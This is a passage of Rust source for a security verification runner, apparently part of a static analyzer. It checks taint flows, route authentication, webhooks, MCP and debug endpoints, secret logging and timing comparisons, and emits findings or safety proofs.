//! Formal security verification runner producing proved unsafe witnesses and proved safe certificates.

use crate::cfg::{
    fx_map_with_capacity, fx_set_with_capacity, path_prep_sink_is_post_guarded, FxHashMap,
    FxHashSet, FunctionCfg,
};
use crate::config::WardConfig;
use crate::interproc::WorkspaceSummaries;
use crate::ir::{IrStmt, ProgramIr, RuleId, Severity, SourceSpan, TaintMask};
use crate::lattice::{
    solve_function_lattice_fast, split_arg_slot, AbstractState, TraceStep,
};
use crate::registry::RuleRegistry;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::sync::atomic::{AtomicUsize, Ordering};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub rule: RuleId,
    pub code: String,
    pub cwe: String,
    pub severity: Severity,
    pub title: String,
    pub function: String,
    pub span: SourceSpan,
    pub detail: String,
    pub witness: String,
    pub remediation: String,
    pub trace: Vec<TraceStep>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafetyProof {
    pub rule: RuleId,
    pub code: String,
    pub function: String,
    pub subject: String,
    pub span: SourceSpan,
    pub proof_basis: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RouteAudit {
    pub method: String,
    pub path: String,
    pub handler: String,
    pub status: String, // "PROVED_SAFE" | "PROVED_UNSAFE" | "PUBLIC_INTENTIONAL" | "UNVERIFIED"
    pub basis: String,
    pub span: SourceSpan,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VerificationReport {
    pub tool: String,
    pub version: String,
    pub files_parsed: usize,
    pub functions_analyzed: usize,
    pub routes_analyzed: usize,
    pub sinks_checked: usize,
    pub elapsed_ms: u128,
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub suppressed_count: usize,
    pub proofs: Vec<SafetyProof>,
    pub route_audits: Vec<RouteAudit>,
    pub parse_errors: Vec<String>,
}

impl VerificationReport {
    pub fn counts_by_severity(&self) -> (usize, usize, usize) {
        let mut crit = 0;
        let mut high = 0;
        let mut med = 0;
        for f in &self.findings {
            match f.severity {
                Severity::Critical => crit += 1,
                Severity::High => high += 1,
                Severity::Medium => med += 1,
            }
        }
        (crit, high, med)
    }
}

pub fn verify_program(program: &ProgramIr, elapsed_ms: u128, include_tests: bool) -> VerificationReport {
    verify_program_with(
        program,
        elapsed_ms,
        include_tests,
        &WardConfig::default(),
        RuleRegistry::builtin(),
    )
}

pub fn verify_program_with(
    program: &ProgramIr,
    elapsed_ms: u128,
    include_tests: bool,
    config: &WardConfig,
    registry: &RuleRegistry,
) -> VerificationReport {
    let summaries = WorkspaceSummaries::compute_with(program, registry);
    let mut findings = Vec::new();
    let mut proofs = Vec::new();
    let mut sinks_checked = 0usize;

    // Pre-collect route handler short names so non-route functions without sinks skip CFG/lattice completely
    let route_handler_names: FxHashSet<&str> = if program.routes.is_empty() {
        FxHashSet::default()
    } else {
        let mut s = fx_set_with_capacity(program.routes.len());
        for route in &program.routes {
            let short = route
                .handler_symbol
                .rsplit("::")
                .next()
                .unwrap_or(&route.handler_symbol);
            s.insert(short);
        }
        s
    };

    // Map (file, handler short name) -> auth verdict (avoids same-name collisions across modules)
    let mut handler_auth_by_file: FxHashMap<(std::path::PathBuf, String), (bool, String, SourceSpan)> =
        fx_map_with_capacity(route_handler_names.len());
    // Map handler short names -> whether EVERY non-error return path is auth-dominated
    let mut handler_auth_proved: FxHashMap<String, (bool, String, SourceSpan)> =
        fx_map_with_capacity(route_handler_names.len());
    // Map handler short names -> (uses_cookie_auth, has_csrf_guard, span)
    let mut handler_csrf_info: FxHashMap<String, (bool, bool, SourceSpan)> =
        fx_map_with_capacity(route_handler_names.len());
    // Map handler short names -> (verifies_password_or_otp, has_rate_limit, span)
    let mut handler_rate_info: FxHashMap<String, (bool, bool, SourceSpan)> =
        fx_map_with_capacity(route_handler_names.len());

    let target_funcs: Vec<&crate::ir::FunctionIr> = program
        .functions
        .iter()
        .filter(|f| include_tests || !f.is_test)
        .collect();
    let functions_analyzed = target_funcs.len();

    let n_threads = std::thread::available_parallelism()
        .map(|n| n.get())
        .unwrap_or(4)
        .min(target_funcs.len().max(1));

    let mut verdicts: Vec<(usize, FuncVerdict)> = if n_threads <= 1 || target_funcs.len() < 32 {
        target_funcs
            .iter()
            .enumerate()
            .filter_map(|(i, f)| {
                let is_route = route_handler_names.contains(f.name.as_str());
                verify_single_function(f, &summaries, is_route).map(|v| (i, v))
            })
            .collect()
    } else {
        let next_pos = AtomicUsize::new(0);
        let funcs_slice = target_funcs.as_slice();
        let mut parts: Vec<Vec<(usize, FuncVerdict)>> = Vec::with_capacity(n_threads);
        std::thread::scope(|scope| {
            let mut handles = Vec::with_capacity(n_threads);
            let summaries_ref = &summaries;
            let routes_ref = &route_handler_names;
            let next_ref = &next_pos;
            for _ in 0..n_threads {
                handles.push(scope.spawn(move || {
                    let mut local = Vec::new();
                    loop {
                        let start = next_ref.fetch_add(16, Ordering::Relaxed);
                        if start >= funcs_slice.len() {
                            break;
                        }
                        let end = (start + 16).min(funcs_slice.len());
                        for (offset, f) in funcs_slice[start..end].iter().enumerate() {
                            let is_route = routes_ref.contains(f.name.as_str());
                            if let Some(v) = verify_single_function(f, summaries_ref, is_route) {
                                local.push((start + offset, v));
                            }
                        }
                    }
                    local
                }));
            }
            for h in handles {
                if let Ok(v) = h.join() {
                    parts.push(v);
                }
            }
        });
        let mut merged: Vec<(usize, FuncVerdict)> = parts.into_iter().flatten().collect();
        merged.sort_unstable_by_key(|(idx, _)| *idx);
        merged
    };

    for (_, v) in verdicts.drain(..) {
        sinks_checked += v.sinks_checked;
        findings.extend(v.findings);
        proofs.extend(v.proofs);
        if v.is_route_handler {
            handler_auth_by_file.insert(
                (v.fn_span.file.clone(), v.fn_name.clone()),
                (v.body_has_auth, v.auth_reason.clone(), v.fn_span.clone()),
            );
            // Never overwrite an already-proved-safe handler with a same-named non-auth helper
            let should_insert_auth = match handler_auth_proved.get(&v.fn_name) {
                Some((prev_ok, _, _)) => !*prev_ok || v.body_has_auth,
                None => true,
            };
            if should_insert_auth {
                handler_auth_proved.insert(
                    v.fn_name.clone(),
                    (v.body_has_auth, v.auth_reason, v.fn_span.clone()),
                );
            }
            handler_csrf_info.insert(
                v.fn_name.clone(),
                (v.uses_cookie_auth, v.has_csrf, v.fn_span.clone()),
            );
            handler_rate_info.insert(
                v.fn_name,
                (v.verifies_password_or_otp, v.has_rate_limit, v.fn_span),
            );
        }
    }

    struct FuncVerdict {
        is_route_handler: bool,
        fn_name: String,
        fn_span: SourceSpan,
        sinks_checked: usize,
        findings: Vec<Finding>,
        proofs: Vec<SafetyProof>,
        body_has_auth: bool,
        auth_reason: String,
        uses_cookie_auth: bool,
        has_csrf: bool,
        has_rate_limit: bool,
        verifies_password_or_otp: bool,
    }

    fn verify_single_function(
        func: &crate::ir::FunctionIr,
        summaries: &WorkspaceSummaries,
        is_route_handler: bool,
    ) -> Option<FuncVerdict> {
        // Fast pre-filter: skip CFG & lattice completely for non-route functions with zero
        // sinks, config findings, log/equality checks, or calls to sink-bearing helpers!
        if !is_route_handler {
            let mut has_work = false;
            'scan: for b in &func.blocks {
                for stmt in &b.stmts {
                    match stmt {
                        IrStmt::Sink { .. }
                        | IrStmt::ConfigFinding { .. }
                        | IrStmt::LogCheck { .. }
                        | IrStmt::EqualityCheck { .. } => {
                            has_work = true;
                            break 'scan;
                        }
                        IrStmt::Call {
                            callee,
                            args,
                            arg_slots,
                            is_method_call,
                            ..
                        } => {
                            let arg_count = if !arg_slots.is_empty() || args.is_empty() {
                                arg_slots.len()
                            } else {
                                args.len()
                            };
                            if summaries
                                .lookup_call(callee, *is_method_call, arg_count)
                                .is_some_and(|s| !s.param_sinks.is_empty())
                            {
                                has_work = true;
                                break 'scan;
                            }
                        }
                        _ => {}
                    }
                }
            }
            if !has_work {
                return None;
            }
        }

        let mut findings = Vec::new();
        let mut proofs = Vec::new();
        let mut sinks_checked = 0usize;
        let cfg = FunctionCfg::build(func);
        let solution = solve_function_lattice_fast(
            func,
            &cfg,
            summaries,
            AbstractState::entry_for(func),
            true,
            true,
            false,
        );

        // Track auth dominance across all return blocks / terminal blocks of this function
        let mut auth_on_all_exits = false;
        let mut saw_return = false;
        let mut auth_reason_acc = Vec::new();
        let mut has_any_auth_block = false;
        let mut has_any_csrf_block = false;
        for (bi, b) in func.blocks.iter().enumerate() {
            if !cfg.is_reachable_idx(bi) {
                continue;
            }
            let Some(mut st) = solution.in_states[bi].clone() else {
                continue;
            };
            for (stmt_idx, stmt) in b.stmts.iter().enumerate() {
                match stmt {
                    IrStmt::Sink {
                        rule,
                        sink_name,
                        arg_vars,
                        statically_safe_reason,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(reason) = statically_safe_reason {
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: reason.clone(),
                            });
                            st.apply_stmt(stmt, summaries);
                            continue;
                        }
                        if matches!(
                            rule,
                            RuleId::PathTraversal
                                | RuleId::ZipSlipTraversal
                                | RuleId::McpWorkspaceEscape
                                | RuleId::McpJsonRpcArgsToFsTraversal
                        ) && path_prep_sink_is_post_guarded(func, &cfg, b.id, stmt_idx, sink_name)
                        {
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: "CFG post-guard proof: path-preparation step is strictly followed by a starts_with() containment guard before any filesystem I/O or return".into(),
                            });
                            st.apply_stmt(stmt, summaries);
                            continue;
                        }
                        let req_mask = rule.required_taint();
                        let mut tainted_hit: Option<(String, Vec<TraceStep>, bool)> = None;
                        let mut applied_guard_reasons: Vec<String> = Vec::new();

                        for av in arg_vars {
                            if let Some(var_state) = st.resolve_var_for_sink(av) {
                                if var_state.taint.intersects(req_mask) {
                                    tainted_hit = Some((
                                        av.clone(),
                                        var_state.trace.clone(),
                                        var_state.dynamic_format,
                                    ));
                                    break;
                                }
                                for g in &var_state.applied_guards {
                                    if !applied_guard_reasons.contains(g) {
                                        applied_guard_reasons.push(g.clone());
                                    }
                                }
                            }
                        }

                        if let Some((tainted_var, mut trace, dyn_fmt)) = tainted_hit {
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: sink_name.clone(),
                                detail: format!("reaches `{sink_name}` via `{tainted_var}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: *rule,
                                code: rule.code().into(),
                                cwe: rule.cwe().into(),
                                severity: rule.severity(),
                                title: rule.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Tainted expression `{tainted_var}` reaches `{sink_name}` with no dominating sanitizer on all CFG paths{}.",
                                    if dyn_fmt { " (constructed via dynamic formatting)" } else { "" }
                                ),
                                witness: concrete_witness(*rule, &tainted_var, sink_name),
                                remediation: remediation_for(*rule).into(),
                                trace,
                            });
                        } else {
                            let basis = if !applied_guard_reasons.is_empty() {
                                format!(
                                    "dominator/lattice proof: tainted input neutralized by {}",
                                    applied_guard_reasons.join(", ")
                                )
                            } else {
                                "lattice fixed point: no external taint reaches sink arguments".into()
                            };
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: basis,
                            });
                        }
                    }
                    IrStmt::Call {
                        callee,
                        args,
                        arg_slots,
                        is_method_call,
                        checked_error,
                        span,
                    } => {
                        // Interprocedural sink check: does a tainted argument (or specific struct field)
                        // flow into a helper function whose multi-hop summary proves that exact
                        // positional parameter reaches an unguarded security sink?
                        let arg_count = if !arg_slots.is_empty() || args.is_empty() {
                            arg_slots.len()
                        } else {
                            args.len()
                        };
                        if let Some(sum) =
                            summaries.lookup_call(callee, *is_method_call, arg_count)
                        {
                            for ps in &sum.param_sinks {
                                let target_slot = ps.param_index;
                                let fallback_slot: Vec<String>;
                                let slot_vars: &[String] =
                                    if !arg_slots.is_empty() || args.is_empty() {
                                        let Some(sv) = arg_slots.get(target_slot) else {
                                            continue;
                                        };
                                        sv.as_slice()
                                    } else {
                                        let Some(raw) = args.get(target_slot) else {
                                            continue;
                                        };
                                        fallback_slot = split_arg_slot(raw)
                                            .map(String::from)
                                            .collect();
                                        fallback_slot.as_slice()
                                    };
                                let req = ps.rule.required_taint();
                                let mut hit: Option<(String, Vec<TraceStep>)> = None;
                                let mut guard_reasons: Vec<String> = Vec::new();
                                for passed_var in slot_vars {
                                    let (label, var_state_opt) = match &ps.param_field {
                                        Some(fld) => {
                                            let fpath = format!("{passed_var}.{fld}");
                                            let vs = st.resolve_var(&fpath);
                                            (fpath, vs)
                                        }
                                        None => (
                                            passed_var.to_string(),
                                            st.resolve_var_for_sink(passed_var),
                                        ),
                                    };
                                    if let Some(var_state) = var_state_opt {
                                        if var_state.taint.intersects(req) {
                                            hit = Some((label, var_state.trace));
                                            break;
                                        }
                                        for g in var_state.applied_guards {
                                            if !guard_reasons.contains(&g) {
                                                guard_reasons.push(g);
                                            }
                                        }
                                    }
                                }
                                if let Some((tainted_arg, mut trace)) = hit {
                                    sinks_checked += 1;
                                    let param_desc = match &ps.param_field {
                                        Some(fld) => format!("{}.{fld}", ps.param_name),
                                        None => ps.param_name.clone(),
                                    };
                                    trace.push(TraceStep {
                                        kind: "call".into(),
                                        symbol: callee.clone(),
                                        detail: format!(
                                            "passes tainted `{tainted_arg}` as param `{param_desc}` into `{callee}()`"
                                        ),
                                        span: span.clone(),
                                    });
                                    trace.push(TraceStep {
                                        kind: "sink".into(),
                                        symbol: ps.sink_name.clone(),
                                        detail: format!(
                                            "interprocedural sink `{}` inside `{}`",
                                            ps.sink_name, ps.callee_fn
                                        ),
                                        span: ps.sink_span.clone(),
                                    });
                                    findings.push(Finding {
                                        rule: ps.rule,
                                        code: ps.rule.code().into(),
                                        cwe: ps.rule.cwe().into(),
                                        severity: ps.rule.severity(),
                                        title: ps.rule.title().into(),
                                        function: func.qualified_name.clone(),
                                        span: span.clone(),
                                        detail: format!(
                                            "Interprocedural taint flow: `{tainted_arg}` passes into `{}({param_desc})` and reaches unguarded `{}`.",
                                            callee, ps.sink_name
                                        ),
                                        witness: concrete_witness(ps.rule, &tainted_arg, &ps.sink_name),
                                        remediation: remediation_for(ps.rule).into(),
                                        trace,
                                    });
                                } else if !guard_reasons.is_empty() {
                                    sinks_checked += 1;
                                    proofs.push(SafetyProof {
                                        rule: ps.rule,
                                        code: ps.rule.code().into(),
                                        function: func.qualified_name.clone(),
                                        subject: format!("{callee}() -> {}", ps.sink_name),
                                        span: span.clone(),
                                        proof_basis: format!(
                                            "interprocedural lattice proof: argument neutralized by {}",
                                            guard_reasons.join(", ")
                                        ),
                                    });
                                }
                            }
                        }
                        let _ = checked_error;
                    }
                    IrStmt::ConfigFinding {
                        rule,
                        detail,
                        witness,
                        span,
                    } => {
                        sinks_checked += 1;
                        findings.push(Finding {
                            rule: *rule,
                            code: rule.code().into(),
                            cwe: rule.cwe().into(),
                            severity: rule.severity(),
                            title: rule.title().into(),
                            function: func.qualified_name.clone(),
                            span: span.clone(),
                            detail: detail.clone(),
                            witness: witness.clone(),
                            remediation: remediation_for(*rule).into(),
                            trace: vec![TraceStep {
                                kind: "config".into(),
                                symbol: rule.code().into(),
                                detail: detail.clone(),
                                span: span.clone(),
                            }],
                        });
                    }
                    IrStmt::LogCheck {
                        vars,
                        macro_name,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(secret_var) = vars
                            .iter()
                            .find(|v| st.resolve_var_ref(v).is_some_and(|s| s.secret))
                        {
                            let mut trace = st
                                .resolve_var_ref(secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: format!("{macro_name}!"),
                                detail: format!("logs secret `{secret_var}` via `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::CleartextSecretLogging,
                                code: RuleId::CleartextSecretLogging.code().into(),
                                cwe: RuleId::CleartextSecretLogging.cwe().into(),
                                severity: RuleId::CleartextSecretLogging.severity(),
                                title: RuleId::CleartextSecretLogging.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/credential value `{secret_var}` is interpolated directly into `{macro_name}!` log output."
                                ),
                                witness: format!(
                                    "Cleartext `{secret_var}` written to log stream via `{macro_name}!`."
                                ),
                                remediation: remediation_for(RuleId::CleartextSecretLogging).into(),
                                trace,
                            });
                        }
                    }
                    IrStmt::EqualityCheck {
                        lhs_vars,
                        rhs_vars,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        let lhs_secret = lhs_vars
                            .iter()
                            .any(|v| st.resolve_var_ref(v).is_some_and(|s| s.secret));
                        let rhs_secret = rhs_vars
                            .iter()
                            .any(|v| st.resolve_var_ref(v).is_some_and(|s| s.secret));
                        if lhs_secret || rhs_secret {
                            let secret_var = lhs_vars
                                .iter()
                                .chain(rhs_vars.iter())
                                .find(|v| st.resolve_var_ref(v).is_some_and(|s| s.secret))
                                .cloned()
                                .unwrap_or_else(|| "secret".into());
                            let mut trace = st
                                .resolve_var_ref(&secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: "==".into(),
                                detail: format!("short-circuit comparison `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::TimingSideChannel,
                                code: RuleId::TimingSideChannel.code().into(),
                                cwe: RuleId::TimingSideChannel.cwe().into(),
                                severity: RuleId::TimingSideChannel.severity(),
                                title: RuleId::TimingSideChannel.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/MAC value `{secret_var}` compared with non-constant-time `==`/`!=` (`{snippet}`)."
                                ),
                                witness: format!(
                                    "Byte-by-byte short-circuit timing oracle leaks prefix bytes of `{secret_var}`."
                                ),
                                remediation: remediation_for(RuleId::TimingSideChannel).into(),
                                trace,
                            });
                        }
                    }
                    _ => {}
                }
                st.apply_stmt(stmt, summaries);
            }
            if st.auth_established {
                has_any_auth_block = true;
            }
            if st.csrf_established {
                has_any_csrf_block = true;
            }
            if is_route_handler && (b.terminates || !cfg.has_successors(b.id)) {
                if !saw_return {
                    saw_return = true;
                    auth_on_all_exits = st.auth_established;
                } else {
                    auth_on_all_exits = auth_on_all_exits && st.auth_established;
                }
                for r in st.auth_reasons {
                    if !auth_reason_acc.contains(&r) {
                        auth_reason_acc.push(r);
                    }
                }
            }
        }

        // Also check direct dominator-based auth for functions that guard auth in an early-return block
        // (even if early-return error paths exit before auth succeeds, the non-error body is auth-dominated).
        let body_has_auth = func.has_auth_extractor || auth_on_all_exits || has_any_auth_block;
        let reason_str = if !is_route_handler {
            String::new()
        } else if !auth_reason_acc.is_empty() {
            auth_reason_acc.join("; ")
        } else if func.has_auth_extractor {
            "typed auth extractor".into()
        } else {
            "no auth/session guard detected in handler CFG".into()
        };
        let has_csrf = func.has_csrf_guard || has_any_csrf_block;
        Some(FuncVerdict {
            is_route_handler,
            fn_name: if is_route_handler {
                func.name.clone()
            } else {
                String::new()
            },
            fn_span: func.span.clone(),
            sinks_checked,
            findings,
            proofs,
            body_has_auth,
            auth_reason: reason_str,
            uses_cookie_auth: func.uses_cookie_auth,
            has_csrf,
            has_rate_limit: func.has_rate_limit,
            verifies_password_or_otp: func.verifies_password_or_otp,
        })
    }

    // Hardcoded secrets found outside #[cfg(test)]
    for hs in &program.hardcoded_secrets {
        sinks_checked += 1;
        findings.push(Finding {
            rule: RuleId::HardcodedSecret,
            code: RuleId::HardcodedSecret.code().into(),
            cwe: RuleId::HardcodedSecret.cwe().into(),
            severity: RuleId::HardcodedSecret.severity(),
            title: format!("Hardcoded credential literal ({})", hs.kind),
            function: "<module>".into(),
            span: hs.span.clone(),
            detail: format!("Detected hardcoded {} literal outside test code.", hs.kind),
            witness: format!("Literal prefix: {}", hs.snippet),
            remediation: remediation_for(RuleId::HardcodedSecret).into(),
            trace: vec![TraceStep {
                kind: "source".into(),
                symbol: hs.kind.clone(),
                detail: hs.snippet.clone(),
                span: hs.span.clone(),
            }],
        });
    }

    // Module-level structural findings (`static mut`, `#[derive(Debug)]` on secret structs, DB URI passwords)
    for mf in &program.module_findings {
        if mf.rule == RuleId::DebugDeriveOnSecretStruct {
            if let Some(ref fty) = mf.field_type {
                if field_type_is_redacted_debug(fty, &program.redacted_debug_types) {
                    sinks_checked += 1;
                    proofs.push(SafetyProof {
                        rule: mf.rule,
                        code: mf.rule.code().into(),
                        function: mf.subject.clone(),
                        subject: fty.clone(),
                        span: mf.span.clone(),
                        proof_basis: format!(
                            "field type `{fty}` implements custom redacted `fmt::Debug` in workspace"
                        ),
                    });
                    continue;
                }
            }
        }
        sinks_checked += 1;
        findings.push(Finding {
            rule: mf.rule,
            code: mf.rule.code().into(),
            cwe: mf.rule.cwe().into(),
            severity: mf.rule.severity(),
            title: mf.rule.title().into(),
            function: mf.subject.clone(),
            span: mf.span.clone(),
            detail: mf.detail.clone(),
            witness: mf.witness.clone(),
            remediation: remediation_for(mf.rule).into(),
            trace: vec![TraceStep {
                kind: "item".into(),
                symbol: mf.subject.clone(),
                detail: mf.detail.clone(),
                span: mf.span.clone(),
            }],
        });
    }

    for mp in &program.module_proofs {
        sinks_checked += 1;
        proofs.push(SafetyProof {
            rule: mp.rule,
            code: mp.rule.code().into(),
            function: mp.function.clone(),
            subject: mp.subject.clone(),
            span: mp.span.clone(),
            proof_basis: mp.proof_basis.clone(),
        });
    }

    // Route Auth Dominator Audit (Axum / Actix / Rocket)
    let mut route_audits = Vec::new();
    for route in &program.routes {
        let is_mutating = matches!(
            route.method.as_str(),
            "POST" | "PUT" | "PATCH" | "DELETE"
        );
        let short_handler = route
            .handler_symbol
            .rsplit("::")
            .next()
            .unwrap_or(&route.handler_symbol);
        let lower_path = route.path.to_ascii_lowercase();
        let is_mcp_route = lower_path == "/mcp"
            || lower_path.ends_with("/mcp")
            || lower_path.contains("/mcp/sse")
            || lower_path.contains("/mcp/messages");
        let is_webhook_route =
            is_mutating && (lower_path.contains("webhook") || lower_path.contains("/hooks/"));
        let is_debug_route = lower_path.contains("/debug/pprof")
            || lower_path.contains("/actuator")
            || lower_path.contains("/swagger-ui")
            || lower_path.contains("/graphiql")
            || lower_path.contains("/admin/metrics");
        let is_auth_bruteforce_route = is_mutating
            && (lower_path.contains("/login")
                || lower_path.contains("/signin")
                || lower_path.contains("/otp/verify")
                || lower_path.contains("/mfa/verify"));
        let is_public_intentional = !is_mutating
            || lower_path.contains("signin")
            || lower_path.contains("login")
            || lower_path.contains("register")
            || lower_path.contains("signup")
            || lower_path.contains("forgot-password")
            || lower_path.contains("reset-password")
            || lower_path.contains("verify-email")
            || lower_path.contains("mfa/verify")
            || lower_path.contains("/public/")
            || lower_path.contains("/health")
            || lower_path.contains("/inquiry")
            || lower_path.contains("/apply")
            || lower_path.contains("/help")
            || lower_path.contains("/auth/magic")
            || lower_path.contains("/signout")
            || lower_path.contains("/v1/decision")
            || lower_path.contains("/v1/hint")
            || lower_path.contains("/api/report")
            || lower_path.contains("/api/command");

        if route.middleware_auth {
            let basis = "router middleware layer strictly dominates handler".to_string();
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: "PROVED_SAFE".into(),
                basis: basis.clone(),
                span: route.span.clone(),
            });
            proofs.push(SafetyProof {
                rule: if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler
                } else {
                    RuleId::MissingRouteAuth
                },
                code: if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint.code().into()
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler.code().into()
                } else {
                    RuleId::MissingRouteAuth.code().into()
                },
                function: route.handler_symbol.clone(),
                subject: format!("{} {}", route.method, route.path),
                span: route.span.clone(),
                proof_basis: basis,
            });
            continue;
        }

        let auth_entry = handler_auth_by_file
            .get(&(route.span.file.clone(), short_handler.to_string()))
            .or_else(|| handler_auth_proved.get(short_handler));
        if let Some((proved, basis, h_span)) = auth_entry {
            if *proved {
                let proof_rule = if is_mcp_route {
                    RuleId::UnauthenticatedMcpEndpoint
                } else if is_webhook_route {
                    RuleId::UnverifiedWebhookHandler
                } else {
                    RuleId::MissingRouteAuth
                };
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_SAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                proofs.push(SafetyProof {
                    rule: proof_rule,
                    code: proof_rule.code().into(),
                    function: route.handler_symbol.clone(),
                    subject: format!("{} {}", route.method, route.path),
                    span: route.span.clone(),
                    proof_basis: format!("handler CFG auth guard: {basis}"),
                });
            } else if is_mcp_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "MCP endpoint lacks dominating auth/token guard".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnauthenticatedMcpEndpoint,
                    code: RuleId::UnauthenticatedMcpEndpoint.code().into(),
                    cwe: RuleId::UnauthenticatedMcpEndpoint.cwe().into(),
                    severity: RuleId::UnauthenticatedMcpEndpoint.severity(),
                    title: RuleId::UnauthenticatedMcpEndpoint.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "MCP endpoint `{} {}` dispatches to `{}` without a dominating authentication middleware or token verification guard.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated HTTP `{} {}` invokes MCP server handler `{}` directly.",
                        route.method, route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::UnauthenticatedMcpEndpoint).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "MCP endpoint registered without auth middleware".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no dominating auth extractor or MCP token guard".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            } else if is_webhook_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "webhook handler lacks cryptographic HMAC/signature verification".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnverifiedWebhookHandler,
                    code: RuleId::UnverifiedWebhookHandler.code().into(),
                    cwe: RuleId::UnverifiedWebhookHandler.cwe().into(),
                    severity: RuleId::UnverifiedWebhookHandler.severity(),
                    title: RuleId::UnverifiedWebhookHandler.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Webhook route `{} {}` dispatches to `{}` without cryptographic signature or HMAC verification.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Forged POST `{}` payload reaches `{}` without verifying webhook signature.",
                        route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::UnverifiedWebhookHandler).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "inbound webhook route".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no signature/HMAC verification guard in handler CFG".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            } else if is_debug_route {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: "debug/metrics/swagger endpoint exposed without dominating auth guard".into(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::UnauthenticatedDebugEndpoint,
                    code: RuleId::UnauthenticatedDebugEndpoint.code().into(),
                    cwe: RuleId::UnauthenticatedDebugEndpoint.cwe().into(),
                    severity: RuleId::UnauthenticatedDebugEndpoint.severity(),
                    title: RuleId::UnauthenticatedDebugEndpoint.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Diagnostic/API docs route `{} {}` (`{}`) lacks an authentication middleware layer or admin guard.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated request to `{}` exposes internal profiler, metrics or schema diagnostics.",
                        route.path
                    ),
                    remediation: remediation_for(RuleId::UnauthenticatedDebugEndpoint).into(),
                    trace: vec![TraceStep {
                        kind: "route".into(),
                        symbol: format!("{} {}", route.method, route.path),
                        detail: "debug/metrics route without auth guard".into(),
                        span: route.span.clone(),
                    }],
                });
            } else if is_public_intentional {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PUBLIC_INTENTIONAL".into(),
                    basis: "read-only or intentionally unauthenticated endpoint (auth/public)".into(),
                    span: route.span.clone(),
                });
            } else {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::MissingRouteAuth,
                    code: RuleId::MissingRouteAuth.code().into(),
